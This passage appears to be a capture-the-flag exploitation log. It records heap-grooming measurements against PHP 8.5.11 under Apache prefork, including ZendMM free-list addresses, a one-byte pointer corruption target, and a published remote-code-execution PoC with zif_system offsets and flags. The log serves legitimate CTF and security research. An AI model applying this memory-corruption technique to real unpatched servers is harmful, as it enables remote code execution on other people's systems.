to 56 bytes, those are the `h` fields: PHP's string hash is seeded per request, so they differ
whenever a new worker answers. Nothing in the window behaves like a free-list pointer being
rearranged by the Cookie.

So the picture is now: one 56-byte-stride array of ini value strings in the request `zend_alloc`
segment at `0x7ffff7001090`, laid out in directive order, 24 usable bytes each, and its shape does not
depend on the Cookie. The chain aimed at `-heap 0x7ffff7001090 -stride 56 -voff 0 -text-off 0` is
therefore addressing the right array; what is still missing is the free-list corruption that makes an
allocation land inside it.

## The free-list words that the Cookie does move (2026-12-02 09:42-09:44)

`valexchange.sh` also needed its dump directory to be unique per shape, not per shape prefix, or all
shapes overwrote one another; the name now carries the shape index. Mirrored to `solver/lab/`.

Dumping the request segment's first 2 KiB (`a=7ffff7000000&alen=2048`) for `-cklen` 16, 20, 24, 28, 32
and for `-cklen 24 -ckgroom 0` shows a stable set of moving words: the row at `7ffff7000060`, and the
pairs at `7ffff7000080`, `...00a0`, `...00c0`, `...00e0`, `...0100`, `...0120`, `...0140`. Those hold
tagged pointers into the segment (`0000f7ff7f90a60e`, `0000f7ff7f001d00`, and alike), which is where
ZendMM keeps its per-bin free lists. Everything else in the first 2 KiB is identical across all six
shapes, including the whole ini array above `0x7ffff7001000` apart from its per-request hash words.

Exactly one of those words, at `7ffff70000e0`, points into the ini array's page, and it does so
identically for all six Cookie lengths. So the Cookie perturbs the free lists at `0x80`-`0x140` but
never hands back a slot that overlaps an ini value: the list head for the bin that would do so is not
among the ones that move. Those seven words are the measurement to attack next, ideally by reading
them back per shape and correlating which one the `CKGROOM`/`cklen` pair steers.

## Twelve-shape sweep against the whole-array oracle (2026-12-02 09:44)

Two more measurements, both negative in the informative way.

First, the ini array's base does not track the Cookie at all. Six shapes (`-cklen` 16, 24, 32;
`-ckgroom` 13, 26, 52; and one with `-ckphase 56`) all reported the first entry at `0x7ffff7001090`
with the same 19 hits in the window above `0x7ffff7001000`. The array is laid out once per request
regardless of how the Cookie is shaped.

Second, a twelve-shape sweep against the **whole array** rather than the three strings `leak.php`
prints. The shapes crossed `-cklen` 24, 25, 27, 28, 30, 31 with `-cktail`, `-ckhead`, `-ckbytes`,
`-ckmid` byte injections and `-ckphase` 24 and 31, all with the 624-byte chain `-ckseq`. Every one
returned the same 19-entry fingerprint `123456789abcd012456`, which is the letters A-S: every entry
still holds its own ruler text.

Ten shapes tried earlier against `/leak.php` agreed with this. So within the Cookie-driven parameter
space, the one-byte write has never been observed to displace any ini value text, and the free-list
words at `0x7ffff7000080`-`0x7ffff7000140` are the only state the Cookie is known to change.

`./bin/ctf instance 26 extend` keeps `flight_name`, so the same container, heap base and libphp base
survive an extend; prefer it over `create`. Extended to `2026-12-02T06:58:16Z`. The `extend` call
sometimes echoes the previous `expires_at`, so confirm with a plain `instance 26`.

## 2026-12-02 (late) The Cookie payload IS resident next to the ini array

`heap.php`'s `a=`/`am=` paths read each mapping with one bounded `fread`, so long needles
looked absent and the old conclusion "the Cookie is not in memory" was an artifact. With a
shared `readmem()` that re-seeks until `alen` bytes arrive (512 tries, 1 MiB chunks) the same
exchange reports `CCCCCCCC` 81 hits, `labfuzz` 18, `%s%d%s` 4, ruler 68 (`tmp/lab/valexc-v26`,
shape `-chunked -mode mix -cmode get -size 1048576 -repeat 1 -ckgroom 26 -cklen 24 -ckurl -ckseq`).

With `-ckseq tmp/lab/ck-v5.hex` the chain text sits at `0x7ffff7001718` and `0x7ffff7001750`
(head word `0x81`) and the cookie filler `CCCCCCCC` at `0x7ffff7001788`, i.e. the cookie values
occupy the same 56-byte bins immediately above the 26 ini value strings (ini array
`0x7ffff7001090`..`0x7ffff7001658`). So the producer/consumer arrangement is correct; what is
missing is a shape that makes one *ini* entry take a cookie slot.

Sweep `tmp/lab/valexc-v27` (marker `tmp/lab/v27.done`): `-cklen` in {16,20,24,28,31,40,48,56,64}
x `-ckphase` in {none,24,31}, `-ckgroom 26`, oracle
`a=7ffff7001000&alen=1200&n=%s%d%s,0123456789ABCDEF`. A shape wins when a `%s%d%s` hit lands at
or below `0x7ffff7001658`, inside an ini entry's value text instead of the cookie slots above it.

## 2026-12-02 (late) What the Cookie actually changes, measured

Full-segment diff (`tmp/lab/valexc-v60`, `arange=7ffff7000000:2097152:32`, `-cklen 24` vs
`-cklen 28`): 6118 rows differ, but inside the ini chunk range only the rows at
`0x7ffff70010a0` and `0x7ffff70010c0` change, and only in the word *after* the value text
(PHP's per-request string hash). Every ini value text is identical for both shapes.

Shape-dependence that does exist is in the ZendMM metadata page. Rows `0x7ffff7000080`-
`0x7ffff7000140` (the per-bin free-list pairs) change completely with `-cklen`, `-cktail`,
`-ckhead`, `-ckbytes` and `-ckphase` (`tmp/lab/valexc-v50`), so the Cookie steers the free
lists. Two live observations from that sweep: the row at `0x7ffff70000e0` third word is
`0000f7ff7fb00e00` for the plain `-cklen 24` shape and `0000f7ff7f800d00` for all four
injected-byte variants, and the words at `0x7ffff7000100`-`0x7ffff7000140` go to zero in the
injected shapes.

Probing the metadata page for a pointer to any of the 26 ini chunk heads
(`n=` with the 26 little-endian chunk addresses, `-ckgroom` 2/13/26/39/52,
`tmp/lab/valexc-v85`): no hit. So at measurement time every ini chunk is allocated and no
free-list head names one.

Two independent header oracles, both constant for 14 shapes:
- live `Content-Type: text/html; charset=UTF-8` (`tmp/lab/lv6`) - Apache supplies this, so it
  tracks `default_mimetype`/`default_charset` on the real instance;
- lab `charset=JJJJJJJJ0123456789ABCDEF` (`tmp/lab/valexc-v40`), which is the ruler text of
  `mkht2.py` entry 9, i.e. a direct read of one ini value from the response header.

Path enumeration on the live instance: `/` and `/index.php` give `200 3431`, `/.htpasswd` gives
`403 308`, everything else `404 305`. Instance extended to `2026-12-02T11:00:29Z` (same
`flight_name`, so the same container and bases).

Open sweep: `tmp/lab/valexc-v90` (marker `tmp/lab/v90.done`), `-ckgroom` 2..66 with producer and
consumers on `/leak.php`, checking whether the groom count alone can make an ini value read as
cookie text.

### Groom sweep with reliable reads

`tmp/lab/valexchange.sh` now restarts Apache per shape (`start_httpd` before each shape). Sweeps
were stalling after about seven shapes because prefork children pile up half-closed keep-alive
connections. All 17 shapes of `-ckgroom` 2..66 now finish in under 30 s (`tmp/lab/valexc-v92`,
marker `tmp/lab/v92.done`).

Result: the chain payload `-ckseq tmp/lab/ck-v5.hex` sits at `0x7ffff7001718` for every groom
count, i.e. always in the cookie slots above the ini array (`0x7ffff7001080`-`0x7ffff7001658`).
The groom count does not steer it. Note the `a=` window path in `heap.php` still under-reads
(`ABS addr=7ffff7001080 len=258` for `alen=600`), so prefer `am=rw-` for address-window reads.

### Consumer-side placement is shape-dependent (`tmp/lab/valexc-v93`, `v94`)

Asking the **consumer** (not the producer) to scan memory with `-cpath "/heap.php?am=rw-&n=%s%d%s"`
shows the chain payload at a shape-dependent address:

| shape | consumer chain address |
|---|---|
| `-ckgroom 26 -cklen 20`, `-cklen 40`, `-ckgroom 52 -cklen 33` | `0x7ffff7002198` |
| `-cklen 31`, `-ckgroom 52 -cklen {26,30,31}`, `-cktail`, `-ckbytes 21:AB`, `-ckhead` | `0x7ffff7001670` |
| several shapes | consumer request timed out, no dump |

`0x7ffff7001670` is the slot immediately after the 26 ini value strings (ini array
`0x7ffff7001090`..`0x7ffff7001658`, 56-byte stride), so the cookie block is packed tight against
the ini array and its start moves in 56-byte steps with the shape. The producer's own copy was at
`0x7ffff7001718` for every shape, so the consumer view is the one that actually moves.

Next: find the knob that makes the ini array allocate *after* the cookie block, so a cookie chunk
is reused as an ini value string. `-ckphase`, `-cksessfirst` and some `-cklen` values currently
lose the consumer request entirely (timeout), which is itself a hint the worker is doing more work
in those shapes.

Harness note: `valexchange.sh` names dump dirs from the shape prefix, so aggregate with
`ls -S $dir/*.html | head -1` (largest file = the heap.php response) rather than assuming `002-`.

## 2026-12-02 (later) pointer form, ini oracle, and what the Cookie does move

**Cookie text pointer found.** Needle `%00%d1%00%7f%ff%7f%00%00` (little-endian
`0x7ffff700d100`, a 56-byte cookie chunk) hits at `0x7ffff700e018` and again at `0x7ffff700e078`,
with the neighbouring pointers `0x...5300`, `0x...7900`, `0x...3900`, `0x...3100` at +9-byte stride
(`0xe021`, `0xe02a`, `0xe033`, `0xe03c`, ...). So ZendMM free-list slots in the request segment are
**plain little-endian pointers laid out 9 bytes apart**, not tagged: a pointer plus a one-byte
field. `0x7ffff700e000` is therefore the list to attack, and it is the second cookie-sensitive
region after the `0x7ffff7000080`-`0x7ffff7000140` metadata rows.
_(Corrected below: read as native words that region is the ASCII text `"Unownw:"`, so it is string
data, not a free list.)_

**Raw-byte probes of the metadata words miss**, so those words are obfuscated, while the `0xe018`
list is not. `heap.php` gained a `d=<hex>[,<hex>…]` decode mode that prints `native=`, `bswap=`,
`>>4=` and `<<4=` for one word so the form can be read without guessing the hex rendering.
_(Corrected: the words are plain little-endian. The apparent obfuscation was `rows()`'s
`strrev(bin2hex())` display; `d=` and the new `q=` mode agree.)_

**Two independent header/ini oracles, both shape-stable.** `-ckgroom 26 -cklen 24` and
`-cklen 31` (which put the consumer chain at `0x7ffff7002198` and `0x7ffff7001670`) give identical
`Content-Type: charset=JJJJJJJJ0123456789ABCDEF` on `/index.php` and identical
`Cannot find session serialization handler "CCCCCCCC0123456789ABCDEF"` on `/leak.php`, for all ten
`-ckphase`/`-cksessfirst` shapes tried (`tmp/lab/valexc-v98`). The ini value strings are the part
of the layout that does **not** move; the Cookie moves the free-list metadata and the cookie block.

**Live replay of the current chain does not fire yet.** Five shapes (`-cklen` 24/28/31/40,
`-ckgroom 52 -cklen 31`) against the live instance all returned the static
`200 3431` digest `865d9a2f3a09e5bd` (`tmp/lab/lv7-*`), so `php_printf` is not being called: the
corrupted slot still has to be steered into an ini entry's value text.
_(Superseded: the stable live baseline measured later is `200 3431` md5 prefix `b26f6dee8428`,
`Content-Type: text/html; charset=UTF-8`. It is byte-identical across two separate sweeps, so the
digest is a usable oracle. The page is the "Julemandens Officielle Hjemmeside" static HTML; the
live server is `Apache/2.4.66 (Ubuntu)` and reports `X-Powered-By: PHP/8.5.11` on the second
request of a connection.)_

Next: sweep `-cklen` 16…48 reading only the free-list head word, and take the shape whose decoded
head lands inside `0x7ffff7001088 + 0x38*i`, i.e. an ini value chunk. `tmp/lab/flhead.sh` and
`tmp/lab/flwin.sh` do the single-shape reads; `PORT=… TAG=… N=0 PPATH=/heap.php?d=… sh
tmp/lab/valexchange.sh` is the reliable harness (it starts httpd itself, which the standalone
scripts have to duplicate).
_(Superseded: use `tmp/lab/oneprobe.sh`, which starts httpd, probes and kills it inside one exec
command, and `tmp/lab/flscan.sh` for the head scan. The correct ini window to land a head in is
`0x7ffff70030b8`..`0x7ffff7003630`.)_

## 2026-12-02 (later still) corrected ini geometry, the free-lists array, and what actually moves

Two earlier claims are wrong and were corrected by direct reads with the new `q=` oracle mode.

**The ini values are not at `0x7ffff7001090`.** `a=7ffff70030b0&alen=200` on the current 33-directive
`.htaccess` shows the value chunks starting at `0x7ffff70030b8` with a 56-byte stride: the ZendMM size
word `0x81` sits at `0x7ffff70030b8 + 0x38*i` and the 24-byte text immediately follows at `+8`, so
`session.name` text is at `0x7ffff70030c0`, `session.serialize_handler` at `0x7ffff7003130`, and
`default_charset` at `0x7ffff7003248` - all confirmed by needle hits for their ruler strings. Each
chunk is `[size word][24 text][hash u64][u32 0x10][u32 0x61][u32 0][u32 0]` = `0x38`. The words at
`+0x20` (hash) differ between requests because of the per-request hash seed, so a one-byte corruption
landing there is invisible in a shape-to-shape diff. The `0x...1090` array is the Cookie block, not the
ini table.

**The "stride-9 pointer array at `0x7ffff700e018`" is not a free list.** With plain little-endian
words it decodes to the ASCII text `"Unownw:"`, i.e. ordinary string data.

**The segment free-lists array is at `0x7ffff7000070`, 31 words, plain little-endian** (the new
`q=<addr>:<len>` heap.php mode prints one native u64 per line, which is why the earlier
"obfuscated pointer" reading is dead: `d=` and `q=` agree). Segment header words: `0x00` self-pointer,
`0x08`/`0x10` the two segment bases, `0x18` `0x000000c30000014b`, `0x50`/`0x58` free-block counters,
`0x60` the heap cookie, then the bin heads at `0x70`, `0x78`, ... `0x158`, then `0x158` = `0x600000`.

**Chain placement is set by Cookie value length only.** With `-ckseq tmp/lab/ck-v5.hex` the
`php_printf` word is found at exactly two addresses `0x38` apart: `-cklen 16`/`20` -> `0x7ffff7001050`
and `0x1080`; `-cklen 24`/`28`/`31` -> `0x7ffff70036e8` and `0x3720`; `-cklen 40` -> `0x7ffff7018020`
and `0x18070`. `-ckgroom` (5..52), `-consumers` (1..12) and `-partlen` do not move it at all. So the
two chain copies sit four 56-byte chunks past the end of the ini array (`0x36e8` vs the last ini chunk
at `0x35f8`..`0x3630`), and no shape tried brings a 56-byte-bin free-list head into the ini range
`0x7ffff70030b8`..`0x7ffff7003630`.

**Harness facts worth keeping.** `labfuzz` takes `-host 127.0.0.1:8137` (there is no `-port`),
`-path` for the producer URL (there is no `-ppath`), `-tls` only for the remote instance, and
`heap.php`'s `alen=` is decimal. The managed sandbox sweeps detached processes, so httpd has to be
started inside the same exec command as the probe: `tmp/lab/oneprobe.sh` does start, probe and kill in
one invocation, picks the response that contains `HEAP lo=` rather than the largest file, and rebuilds
a per-port config from `tmp/lab/httpd.conf`. `tmp/lab/flscan.sh` is the free-list-head scan on top of
it.

**Negative results that narrow the search (2026-12-02, latest).** With the corrected ini window,
three sweeps were run against the lab, each shape on a fresh prefork worker via `oneprobe.sh`:

- 36 live shapes (`-cklen` 16/20/24/28/31/40, `-ckgroom` 2/13/26/52, `-ckphase` 24/31,
  `-cksessfirst`, `-ckname zz`, `-cktail`, `-ckhead`, `-ckmid`, `-groom 8`, `-groomlen 40`,
  `-partlen 2048`, `-mode` urlenc/multipart/fields/raw): every one `200 3431` md5 `b26f6dee8428`
  with `charset=UTF-8`. Dumps in `tmp/lab/lv10/` and `tmp/lab/lv11/`.
- 18 shapes varying `-ckname` length from 11 to 30: no bin head in `0x7ffff7000070`..`0x158` lands
  inside `0x7ffff70030b8`..`0x7ffff7003630`. Cookie-name length does move a head, but only within
  the Cookie block: name length 1..10 -> `0x7ffff7001120`, 14 -> `0x7ffff7001720`, 20 ->
  `0x7ffff7001ae0`, 32 -> back to `0x7ffff7001120` (`tmp/lab/namesweep.txt`, `tmp/lab/ns2.txt`).
- 12 shapes read back the whole ini array (`a=7ffff70030b8&alen=592`): every entry still carries its
  own ruler text, so no shape makes an ini entry read Cookie bytes (`tmp/lab/collide.txt`). Rows are
  printed 32 bytes at a time, so a ruler straddling a row boundary looks like a mismatch; those are
  alignment artifacts, not corruption.

Open lead: the chain copies are pinned by Cookie value length at `0x7ffff70036e8`/`0x3720` for
`-cklen` 24..31, four chunks past the ini array, and no Cookie-side knob moves them. The untested
lever is therefore the ini side, which we do control in the lab: change the ruler value lengths in
`tmp/lab/htdocs/.htaccess` (32, 40, 48, 64 bytes) so the ini chunks and the chain chunks share a
bin, and watch for the two ranges to interleave.

## 78. Ruler-length sweep: the ini array is fixed at 0x7ffff7002018 and one bin is one byte away (2026-12-02 12:27Z)

`tmp/lab/rlscan.sh` (new) rewrites `tmp/lab/htdocs/.htaccess` with 26 `php_value` ruler strings of an
exact length, locates the array with a `len`-word filter and reads the free-list words in the same
run. Two probe corrections came out of it:

- `pre`, `post` and `alen` in `heap.php` are cast with `(int)`, so they must be given in **decimal**;
  `pre=0x18` silently reads 0 and prints empty `head=`/`tail=`.
- The ini values live in the **persistent mapping**, not the brk heap (which is
  `0x555555609000`-`0x55555591b000` here). A bare `n=` search only covers the brk heap, so the ini
  entries are only found with `a=7ffff7000000&alen=16384` plus `pre=24`, which brings the
  refcount/hash/len word into `head=`. The len word is the third 16-hex group, i.e. field 7.

Measured, with `-ckgroom 26` and `-cklen` equal to the ruler length:

| ruler | ini text base | ini text last (Za) | stride | head at free-lists slot 0x98 |
|-------|---------------|--------------------|--------|------------------------------|
| 24 | 0x7ffff7002018 | 0x7ffff7002500 | 0x31 | 0x7ffff7076380 |
| 40 | 0x7ffff7002018 | 0x7ffff70026d0 | 0x43 | 0x7ffff7003818 |
| 64 | 0x7ffff7002018 | 0x7ffff7002838 | 0x50 | 0x7ffff7003818 (`-cklen 40`) |

The base does not move with the ruler length, only the array's top end does. `-cklen` 16, 20 and 40
all give head `0x7ffff7003818`; 24 and 28 give `0x7ffff7076380`; 31 gives `0x7ffff7074380`.

The chain behind head `0x7ffff7003818`, read with `q=7ffff7003800:c0`:

```
Q 7ffff7003810 380f3ce9a8508679     Q 7ffff7003840 31f010aa8a1b045d
Q 7ffff7003818 00007ffff7003850     Q 7ffff7003848 700f3ce9a8508679
Q 7ffff7003820 00007ffff7003848     Q 7ffff7003850 00007ffff7003888
Q 7ffff7003868 09f010aa8a1b045d     Q 7ffff7003870 00007ffff7003898
Q 7ffff7003880 a80f3ce9a8508679     Q 7ffff7003888 00007ffff70038c0
```

**Lead.** With ruler 64 the ini value chunks sit at `0x7ffff7002018 + k*0x50`, so their low byte runs
over `18, 68, b8, 08, 58, a8, 48, 98, ...`. The chain above contains the links `0x7ffff7003848` and
`0x7ffff7003898`, whose low bytes `48` and `98` are already in that set. Changing only the second
byte, `0x38 -> 0x22`, therefore points the bin at an ini entry's own value chunk:
`0x7ffff7003848 -> 0x7ffff7002248` and `0x7ffff7003898 -> 0x7ffff7002298` are single-byte edits that
land inside the array. This is the first shape where one corrupted byte reaches an ini entry.

Next: confirm which of `0x3848`/`0x3898` is a real `next_free_slot` (chunk header words are the
`...3ce9a8508679` / `...f010aa8a1b045d` pairs) rather than a pointer inside a live chunk, then drive
the exchange so the corrupted chunk is popped and the following allocation overlaps the ini text.

## 79. The editable link and the exact target byte (2026-12-02 12:28Z)

Reading the same dump as a ZendMM chain, the user area of a free chunk starts at chunk+0x10 and its
first word is `next_free_slot`, so the editable words are the ones whose value is a pointer to the
next chunk's user area:

| stored at | value | chunk base | reads as |
|-----------|-------|------------|----------|
| 0x7ffff7003818 | 0x7ffff7003850 | 0x7ffff7003808 | head popped first |
| 0x7ffff7003850 | 0x7ffff7003888 | 0x7ffff7003840 | header word 0x31f010aa8a1b045d |
| 0x7ffff7003870 | 0x7ffff7003898 | 0x7ffff7003860 | header word 0x09f010aa8a1b045d |
| 0x7ffff7003888 | 0x7ffff70038c0 | 0x7ffff7003878 | |

`0x7ffff7003820` holds 0x7ffff7003848 too, but that word sits past the 8-byte link inside the chunk
at 0x3808, so it is stale content, not a link: only the four rows above are links.

At ruler 64 the ini value texts are exactly `0x7ffff7002018 + k*0x50` (A..Z, measured stride
`(0x2838-0x2018)/25 = 0x50`), and a zend_string's text is at chunk+0x18, so an allocation handed the
user area `0x7ffff7002298` writes straight over a value text. `k = 8` is the ninth directive, which is
`include_path` in `tmp/lab/htdocs/.htaccess`.

**Concrete shape to drive:** ruler 64, `-cklen 40`, corrupt the byte at `0x7ffff7003871` from `0x38` to
`0x22`. That turns the link stored at `0x7ffff7003870` from `0x7ffff7003898` into `0x7ffff7002298`, and
the allocation after the one that pops `0x7ffff7003860` lands on `include_path`'s value text. The byte
to change is the second byte of a `next_free_slot`, which is what the producer/consumer exchange
already overwrites, so no second primitive is needed.

To check it: after the corrupted exchange, read `0x7ffff7003870` back (it should read
`00007ffff7002298`) and read the `include_path` text with `n=Ia&pre=24&post=8` plus
`a=7ffff7000000&alen=16384`; the text should be the consumer Cookie value rather than the ruler.

## 80. Placement map of the ini array against the 56-byte bin (2026-12-02 12:34Z)

`tmp/lab/setruler.sh` (new) writes the lab `.htaccess` with an exact value length, and `rlscan.sh`
now also takes `CKLEN` (bin size decoupled from the ruler), `COUNT` (how many ini entries) and
`NAMELEN` (arbitrary ini name length). Its locator takes the span from the min/max of the hits whose
`len` word matches, so any entry count works.

The ini value strings are allocated in the **request** heap (`0x7ffff7000000`), not the persistent
one, and their base takes one of two values:

| ruler value length | ini value base | last value text | step | head at slot 0x98 | head at slot 0xb0 |
|-----|-----|-----|-----|-----|-----|
| 8-15 | 0x7ffff7002018 | 0x7ffff700236f | 0x21 | 0x7ffff7003348 | - |
| 16-20 | 0x7ffff7001048 | 0x7ffff700144c | 0x28 | 0x7ffff7002348 | - |
| 24 | 0x7ffff7002018 | 0x7ffff7002500 | 0x31 | **0x7ffff7002818** | - |
| 40 | 0x7ffff7002018 | 0x7ffff70026d0 | 0x43 | 0x7ffff7003348 | - |
| 56 | 0x7ffff7002018 | 0x7ffff7002830 | 0x50 | 0x7ffff7003348 | 0x7ffff7002840 |
| 64 | 0x7ffff7002018 | 0x7ffff7002838 | 0x50 | 0x7ffff7003348 | 0x7ffff7002840 |
| 72 | 0x7ffff7002018 | 0x7ffff7002990 | 0x5e | 0x7ffff7003348 | - |

Readings:

- The step equals the value's own chunk size, so the value texts sit at `base + k*step` and a chunk
  boundary is always reachable by a low-byte edit if the bin is in the same page.
- `-ckgroom` 8, 16, 24, 26, 32, 40, 48 does **not** move slot 0x98; only `-cklen` and the ini array
  size do.
- Slot 0xb0 (the 224-byte class, which is the `$_COOKIE` hash's `arData`) always lands exactly at
  `last value text + 8`: 0x7ffff7002840 at ruler 56/64, 0x7ffff7002480 at COUNT 8, 0x7ffff7002540 at
  COUNT 12, 0x7ffff7002660 at COUNT 16, 0x7ffff7002360 at COUNT 20. It is the chunk allocated
  straight after the ini values, which is why it tracks them exactly.
- Closest approach of the 56-byte bin to the array so far: head `0x7ffff7002818` at ruler 24, which is
  `0x318` above the last value text at `0x7ffff7002500`.
- New knob found at the end: `NAMELEN` (arbitrary ini names such as `qz01`) pushes the value strings
  out of the request heap entirely - with name lengths 2, 4, 10 and 16 no `len` word matches in
  `a=7ffff7000000&alen=16384`, so those values live in the persistent heap instead. Known directive
  names keep them in the request heap.

Next: combine `NAMELEN` with the ruler length, and try `-consumers` at ruler 24, where the head is
nearest. The goal is a 56-byte head whose page matches an ini value text's page so that the single
displaced low byte lands the cookie string on the value.

## 81. Consumers are inert, arbitrary ini names move the values out of reach (2026-12-02 12:35Z)

Two more axes measured, both at ruler 24:

- `-consumers` 1, 2, 3, 4, 6, 8 all leave the 56-byte head at `0x7ffff7002818`. Together with
  `-ckgroom` 8-48 that makes nine settings in a row that do not move it.
- `rlscan.sh` now walks several windows at once with `arange=<base>:<total>:<step>` plus the explicit
  `alen=16384` (the `alen` default is 256 bytes, which silently limited the walk to 16 KB).
- `NAMELEN` 2, 4 and 8: no value is found anywhere in the first 256 KB of the request heap, while
  `NAMELEN=0` (the `session.*` names) gives the usual `0x7ffff7002018`..`0x7ffff7002500`. So with
  arbitrary directive names PHP keeps the value strings in the persistent heap and never duplicates
  them per request. Keep the known names, because the cookie strings are request-heap and the overlap
  has to happen there.

**Working model for why the head sits above the array.** The ini values are parsed first in a request,
so they always get the low chunks, and the first free 56-byte chunk is whatever the previous request on
that worker left over: the bins survive request shutdown. Every head seen ends in `18`, `48` or `a8`,
which is consistent with the bin being repopulated from the tail of the previous request's cookie
region rather than from a fresh arena. That points at the sequence, not the single shape: alternate a
request with a large ini array (ruler 64) and a probe request with a small one (ruler 24), so the
freed 56-byte chunks from the large layout fall inside the small layout's value texts
(`0x7ffff7002018`..`0x7ffff7002500`). `oneprobe.sh -N` (the `N` env) already controls how many
exchanges one worker serves, so this is testable without new tooling.

## 82. Whole free-lists array at ruler 24: no bin head is inside the value band (2026-12-02 12:36Z)

`tmp/lab/altseq.sh` (new) serves two different `.htaccess` layouts from the *same* prefork worker, so
the bins left by the first request are the ones the second request allocates from. Result at
`64 -> 24`: the 56-byte head is still `0x7ffff7002818`. The head is therefore a property of the current
layout, not of the previous request, which matches the determinism noted on 01.12.

`q=7ffff7000040:600` reads every size class in the segment at ruler 24, `-ckgroom 26 -cklen 16`. The
heads, as `slot = value`:

```
0x70 f700b070   0x78 f706e090   0x80 f709d420   0x88 f706d4b0   0x90 f7001ae0
0x98 f7002818   0xa0 f7092100   0xa8 f70125f0   0xb0 f7009000   0xb8 f70113f0
0xc0 f708e400   0xc8 f708a960   0xd0 f708d480   0xd8 f70862a0   0xe0 f7008100
0xe8 f7003500   0xf0 f70bc000   0xf8 f70bb000  0x100 f70a9200  0x108 f700c000
```

Not one of them is inside `0x7ffff7002000`-`0x7ffff7002520`, the value band. `0x90` is the only head
below the array (`0x7ffff7001ae0`) and `0x98` the only one just above it (`0x7ffff7002818`), so the
array lies in the 0x318-byte gap between two live regions rather than in a free region.

Consequence for the plan: the overlap has to be created *within* the cookie region, or the cookie region
has to be pulled down. The gap between the last value text (`0x7ffff7002500`) and the first cookie chunk
(`0x7ffff7002818`) is filled by the `$_COOKIE` hash and the cookie name strings, and `-ckgroom` does not
change it because it counts pairs, not bytes. Untried knobs that change that gap: `-size` (the multipart
body size) and `-partlen` combined with long cookie names, plus `COUNT` with the long `session.upload_*`
names, whose key chunks interleave with the values.

## 83. Body size and repeated ini directives are also inert (2026-12-02 13:01Z)

Two more axes at ruler 48/24, `-ckgroom 26 -cklen 16`, all leaving the 56-byte head unchanged:

- `-size` (multipart body) 1024, 4096, 16384, 65536, 262144, 1048576, 3000000 at ruler 24: head stays
  `0x7ffff7002818` in all seven.
- `REPEAT` in `setruler.sh` (new), which writes each directive N times with a distinct value so the
  config parse allocates and frees extra value strings: 1, 3, 8, 20 at ruler 48 all give head
  `0x7ffff7003348`. The freed parse-time strings do not seed the 56-byte bin the cookies come from.
- Rulers 42, 44, 46, 48, 50, 52 at `-cklen 16`: head `0x7ffff7003348` for every one.

The head only ever takes one of three values in this lab, and the ruler length picks which: `0x2348`
(rulers 16-20), `0x2818` (ruler 24), `0x3348` (rulers 8-15 and 40-72). The array's own span for ruler 48
is `0x7ffff7002018`..`0x7ffff70026d8`, so ruler 24 remains the closest fit and no tested axis closes the
last `0x318`.

Axes now measured and their effect on the 56-byte head: `-cklen` (moves it), ruler value length (moves
it), `-ckgroom` (no), `-consumers` (no), `-size` (no), `-partlen` (no, earlier), previous request's
layout on the same worker (no), `COUNT` (moves the array, not the head), `NAMELEN` (moves the values to
the persistent heap), `REPEAT` (no).

## 84. Live instance matches the lab, and long rulers finally overlap the cookie block

Two results, both from new harnesses.

**Live vs lab (`tmp/lab/cmplive.sh`).** The remote instance ships no files (`./bin/ctf files 26` says
"no files") and its docroot has only `/index.php`; `/heap.php` is a lab-only page (remote answers
`404`, 305 bytes). The remote page does not echo the cookie at all, so the remote observable is just the
counter body, which is byte-stable. Measured: for cookie sizes 8, 16, 24, 40, 48, 56, 64, 72 the lab and
the remote return the *same* body (`200`, 3431 bytes, md5 prefix `b26f6dee84`), and for ruler lengths
8-72 crossed with cookie sizes 16 and 24 the lab reproduces that exact body in all 18 shapes. So nothing
about the remote layout contradicts the lab model, and none of those shapes moves the corrupted word into
printed text. Note the lab must now load `challenges/Den_gode_gamle_web_server/work/libphp.so` and must
not `LoadModule mpm_prefork` (the mpm is static in this build), and httpd's `-f` path is resolved against
`-d` (ServerRoot), so config paths have to be absolute.

**Overlap regime (`tmp/lab/ckpos.sh`).** heap.php's needle search needs `pre` and `post` set, and the
needles are looked for in the `a=` window. Two needles in one request give the placement directly: a 16-byte
run of `C` finds the cookie block (the `-ckseq` blob padding), and a run of `R-4` `a` finds one spot per
ini value, so the last hit is the end of the value band. Addresses are stable under `setarch -R`.

| ruler | value band | cookie block | overlap |
|---|---|---|---|
| 56 | 0x7ffff7002019 - 0x7ffff7002830 | 0x7ffff70030c0 | no, 0x890 gap |
| 256 | 0x7ffff7002019 - 0x7ffff70040a9 | 0x7ffff7003e18 - 0x7ffff7004504 | yes |
| 320 | 0x7ffff7002019 - 0x7ffff70045a9 | 0x7ffff7004418 - 0x7ffff7006704 | yes |
| 384 | 0x7ffff7002019 - 0x7ffff700c2d7 | 0x7ffff70045e0 - 0x7ffff7004706 | yes, inside |
| 448 | 0x7ffff7002019 - 0x7ffff700d557 | 0x7ffff70045e0 - 0x7ffff7004706 | yes, inside |
| 512 | 0x7ffff7002019 - 0x7ffff7005ea9 | 0x7ffff7005c18 - 0x7ffff7008704 | yes |
| 640 | 0x7ffff7002019 - 0x7ffff7004d1b | 0x7ffff70065e0 - 0x7ffff7006706 | no again |

Ruler 512 and 576 measured identically, and 640 falls out of overlap again, so the value stride changes
class with the ruler and the overlap is not monotonic in length; 384 and 448 are the deepest so far.

## 85. Published PoC: what transfers to the remote and what does not

The bug is the "php2shell" pair, CVE-2026-109618 (OOM corruption) and CVE-2026-109619 (stale global
state), fixed in PHP 8.5.12, so 8.5.11 is vulnerable. Advisory: GHSA-6wmf-4rv5-p3rp and
GHSA-w8hw-w9fx-j79w.

Best fit is `github.com/3em0/php2shell` (`~/github-others/php2shell`), which reports 6/6 one-shot RCE on
`php:8.5.11-apache` with the `official` profile: Apache prefork + mod_php, amd64, no `session_start()`.
Its stages are worker rotation, a Zend MM chunk-base leak, a libphp-base leak, then a fake `reference`
pinned over `PS(http_session_vars)` whose HashTable has `pDestructor = zif_system`. Clone is clean: three
Python files, `subprocess` only for `docker exec`/`docker cp`, a self-contained ELF symbol parser, no
install hooks, no external hosts beyond 127.0.0.1.

Offsets must come from our own module, not the profile: `nm` on `work/libphp.so` (25712880 bytes, the same
file the remote serves at `/libphp.so`) gives `zif_system = 0x59d8e0` and `zval_ptr_dtor = 0x7b2dd0`,
whereas the 8.5 profile assumes `0x5996e0` / `0x7b47a0`. Use `--no-auto-offsets --zif-offset 0x59d8e0
--dtor-offset 0x7b2dd0`.

Remote run: stage 1 misses every time. Five producer sizes (`--huge-mb` 8, 64, 128, 256, 448) and both
profiles (`official` htdata `0x690d8`, `lab` htdata `0x6e0d8`) all print `heap leak missed`. The reason is
visible in the headers: the remote never sends `Set-Cookie`, not on a plain GET and not on a multipart POST
